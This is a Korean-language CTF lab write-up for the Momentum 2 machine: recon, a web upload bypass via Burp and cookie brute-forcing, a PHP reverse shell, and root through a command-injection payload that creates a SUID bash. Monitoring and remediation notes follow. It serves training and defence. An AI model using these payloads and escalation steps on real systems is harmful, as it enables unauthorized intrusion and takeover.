# 5주차 - CTF: Momentum 2 (웹 → 리버스 셸 → 권한 상승)

> 목표: 호스트 발견 → 웹 취약점으로 리버스 셸 획득(www-data) → SUID/명령 주입으로 root
> 대상: `192.168.56.109` (Momentum 2), 공격자 칼리 `192.168.56.71` (host-only)

---

## 1. 명령어 정리

### 네트워크 설정 (nmcli, host-only)

| 명령어 | 기능 |
|---|---|
| `nmcli con show` | 연결(커넥션) 목록 확인 |
| `nmcli con mod host-only ipv4.method manual ipv4.addresses 192.168.56.71/24` | host-only에 수동 IP 지정 |
| `nmcli con up host-only` | 해당 연결 활성화 |
| `ip -br a` | 인터페이스 상태를 한 줄씩 간략(brief) 출력 |

### 정찰 (스캔)

| 명령어 | 기능 |
|---|---|
| `sudo nmap -sn 192.168.56.0/24` | 호스트 발견(스윕) - 살아있는 IP만 |
| `sudo nmap -A -p- 192.168.56.109` | 전체 포트(-p-) + 서비스/OS 상세(-A) |
| `sudo dirb http://192.168.56.109` | 디렉터리/파일 탐색 |
| `sudo gobuster dir -u http://192.168.56.109 -w /usr/share/wordlists/dirbuster/directory-list-2.3-medium.txt -x html,txt,php,php.bak,bak` | 확장자 지정(-x) 디렉터리 브루트포스 |

### 웹셸 준비

| 명령어 | 기능 |
|---|---|
| `sudo curl http://192.168.56.109/ajax.php.bak` | 백업 파일 소스 확인 |
| `sudo cp /usr/share/webshells/php/php-reverse-shell.php rshell.php` | 리버스 셸 복사 |
| `sudo vi rshell.php` | 내 IP/포트로 수정 |

### 셸 획득 / 권한 상승

| 명령어 | 기능 |
|---|---|
| `sudo nc -lvnp 1234` | 리스너 대기 (-l 리슨, -v 상세, -n DNS 안 함, -p 포트) |
| `ssh athena@192.168.56.109` | 획득한 계정으로 접속 |
| `find / -perm -4000 -type f 2>/dev/null` | SUID 설정 파일 검색 |
| `sudo -l` | 내가 sudo로 돌릴 수 있는 명령 확인 |
| `/tmp/bash -p` | SUID bash를 실권한 유지(-p)로 실행 |

### 참고: 쿠키 후보 생성 (파이썬)

```python
a = 65
for i in range(26):
    print(chr(a + i))
```
- `chr(65)` = `A` → A부터 Z까지 출력. 반대는 `ord('A')` = 65.
- 쿠키 끝 한 글자 후보(A-Z)를 만드는 용도. 셸로는 `echo {A..Z}`.

---

## 2. 어려운 부분

### (1) 업로드 요청을 통째로 재구성 - 원래 3줄 자리에 쿠키부터 끝까지
- **왜 막혔나**: `dashboard.html`의 `uploadFile()`은 `file` 하나만 `ajax.php`로 POST한다. Burp로 잡은 요청에는 원래 `file` 파트 **3줄만** 있었다.
- **어떻게 풀었나**: 서버(`ajax.php`)는 `file` 외에 **`admin` 쿠키 + `secure` 필드**도 검사한다(`.bak` 소스에서 확인). 그래서 그 3줄 자리에 **쿠키 헤더 + `secure` 파트(값 `valid`) + `file` 파트**를 모두 구성해 넣어야 통과한다.
- **원리**: 클라이언트 JS에는 검증 로직이 없다. 검증이 전부 서버에 있으니, 프록시로 요청을 직접 만들어 조건을 맞추면 그대로 통과한다.

### (2) 쿠키 값 자체를 Intruder로 탐색
- **왜 막혔나**: `admin` 쿠키 값을 처음부터 알 수 없었다. `.bak` 소스에 "끝에 대문자 한 글자 더" 힌트만 있었다.
- **어떻게 풀었나**: Burp **Intruder**로 쿠키 끝 한 자리에 마커를 걸고 A-Z를 자동 전송(brute force). 통과하는 값 = **R** 을 응답 차이로 찾아냈다.
- **원리**: 통과/실패는 보통 **응답 길이(Length)나 상태 코드**가 달라서 구분한다. 파이썬 `chr` 스크립트로 뽑은 A-Z가 이 후보 목록과 연결된다.

### (3) 멀티파트 마지막 속성 뒤 세미콜론 제거
- **왜 막혔나**: `Content-Disposition: form-data; name="secure";` 끝에 세미콜론이 붙어 있었다.
- **어떻게 풀었나**: 세미콜론을 제거(`name="secure"`).
- **원리**: 멀티파트에서 세미콜론은 **속성과 속성 사이 구분자**다. 마지막 속성 뒤 세미콜론은 서버가 **빈 속성**으로 오해해 `secure` 값을 제대로 못 읽을 수 있다.

### (4) `/tmp/bash` vs `/tmp/bash -p` - SUID인데 root가 안 됨
- **왜 막혔나**: SUID를 건 `/tmp/bash`를 그냥 실행했더니 `whoami`가 `athena`로 나왔다.
- **어떻게 풀었나**: `-p` 옵션을 붙여 `/tmp/bash -p` 로 실행 → `euid=0(root)`.
- **원리**: bash는 **보안상 기본적으로 실효 권한(euid)을 실제 권한(uid)으로 떨어뜨린다.** `-p`(privileged)를 줘야 SUID로 얻은 euid를 유지한다. 권한 상승에서 자주 놓치는 지점.

### (5) cookie-gen.py 명령 주입
- **왜 막혔나**: `sudo -l` 결과 athena가 `cookie-gen.py`만 root로 돌릴 수 있었다. 직접 root 셸을 못 땄다.
- **어떻게 풀었나**: seed 입력칸에 `21;cp /bin/bash /tmp/bash;chmod u+s /tmp/bash` 를 넣어, SUID bash를 만들고 `/tmp/bash -p`로 root 획득.
- **원리**: 스크립트가 `cmd = "echo %s >> log.txt" % seed` 를 만들고 `subprocess.Popen(cmd, shell=True)`로 실행한다. `shell=True`라 입력값의 `;`가 **명령 구분자**로 해석돼, 뒤 명령이 그대로 실행된다.

---

## 3. 내용 정리

### 전체 공격 흐름

1. **정찰**: `nmap -sn`으로 `192.168.56.109` 발견 → `nmap -A -p-`로 열린 포트/웹 서비스(Apache) 확인.
2. **디렉터리 탐색**: `dirb`/`gobuster`. 특히 gobuster `-x ...,php.bak,bak`로 **백업 파일까지** 탐색 → `ajax.php.bak` 노출 발견.
3. **소스 분석**: `curl`로 `.bak` 소스 확인 → `admin` 쿠키 + POST 값 검사 로직 파악.
4. **업로드 우회**: Firefox → Burp(`127.0.0.1:8080`) 프록시 → 업로드 요청 가로채기 → 쿠키(Intruder로 찾은 값) + `secure=valid` + `rshell.php` 구성해 전송 → 업로드 성공.
5. **리버스 셸**: `nc -lvnp 1234` 대기 → `rshell.php` 실행 트리거 → **www-data** 셸 획득.
6. **정보 수집**: `/home/athena/user.txt`에서 user FLAG, `password-reminder.txt`에서 비밀번호 힌트(`myvulnerableapp[Asterisk]`).
7. **SSH 접속**: 얻은 비밀번호로 `ssh athena@...` → 안정적인 셸 확보.
8. **권한 상승**: `find -perm -4000`로 SUID 조사, `sudo -l`로 **NOPASSWD sudo python3 cookie-gen.py** 발견 → seed 명령 주입 → SUID bash → `/tmp/bash -p` → **root** → `/root/root.txt`.

### 핵심 개념

**프록시(포워드 프록시)와 Burp Suite**
- 클라이언트와 서버 사이에서 요청/응답을 가로채 **보고, 수정하고, 재전송**하는 중간 도구.
- `127.0.0.1:8080`에서 로컬로 돌아 브라우저가 이 프록시를 먼저 거치게 설정. IP를 숨기는 용도가 아니다.
- 팀 프로젝트의 web01은 서버 앞에 서는 **리버스 프록시**였고, 이건 클라이언트 쪽에 서는 **포워드 프록시**라는 점이 대비된다.

**Burp Intruder**
- 요청의 특정 위치에 값을 자동으로 바꿔가며 반복 전송하는 기능. 쿠키 끝 한 자리에 A-Z 넣어 26번 자동 전송.
- 성공 값은 응답 Length/상태 코드 차이로 식별.

**멀티파트(multipart/form-data) 구조**
- `boundary`로 각 파트를 구분. 각 파트는 `Content-Disposition: form-data; name="..."` 헤더 + 빈 줄 + 값.
- 세미콜론은 속성 구분자. 마지막 속성 뒤 세미콜론은 파싱 오류를 유발할 수 있다.

**SUID와 `-p` 옵션**
- SUID(`chmod u+s`)가 걸린 실행 파일은 실행 시 **소유자 권한**을 얻는다. root 소유 + SUID면 root 권한.
- 단, bash는 기본적으로 euid를 uid로 낮추므로 `-p`로 실권한을 유지해야 한다.

**명령 주입(Command Injection)**
- 사용자 입력을 셸 명령 문자열에 그대로 끼워 넣고 `shell=True`로 실행하면, `;` `|` `&&` 같은 메타문자로 추가 명령을 실행할 수 있다.

### 관점별 정리

**관제 요원 관점**
- **brute force 탐지**: 짧은 시간에 같은 URL로 조금씩 다른 요청이 수십 번(Intruder) → 공격 정황. 업로드 직전의 이런 패턴을 묶어서 본다.
- **리버스 셸 탐지**: 웹 계정(www-data)이 외부로 연결을 거는 아웃바운드 + 셸 프로세스 생성이 전형적 침해 신호.
- **권한 상승 탐지**: `/tmp` 등 쓰기 가능 경로에 **SUID 바이너리 생성**은 강한 권한상승 지표.

**취약점 진단팀 관점**
- **클라이언트 검증만 두면 안 됨**: `uploadFile()`에 필터가 없어 프록시로 전부 우회됨. 검증은 반드시 서버에서.
- **백업 파일 노출**: `.bak`로 소스가 그대로 노출 → 검증 로직이 공개됨. 웹 루트에 백업/임시 파일을 두면 안 된다.
- **rate limiting 부재**: 쿠키 한 자리를 26번 만에 맞힘 → 요청 횟수 제한이 없다.
- **안전하지 않은 sudo/코드**: `shell=True` + 사용자 입력 + NOPASSWD sudo 조합. 둘 중 하나만 막아도 공격이 성립하지 않는다. (쿠키로 권한 판단하는 것 자체도 취약 - 세션 검증이 맞다.)
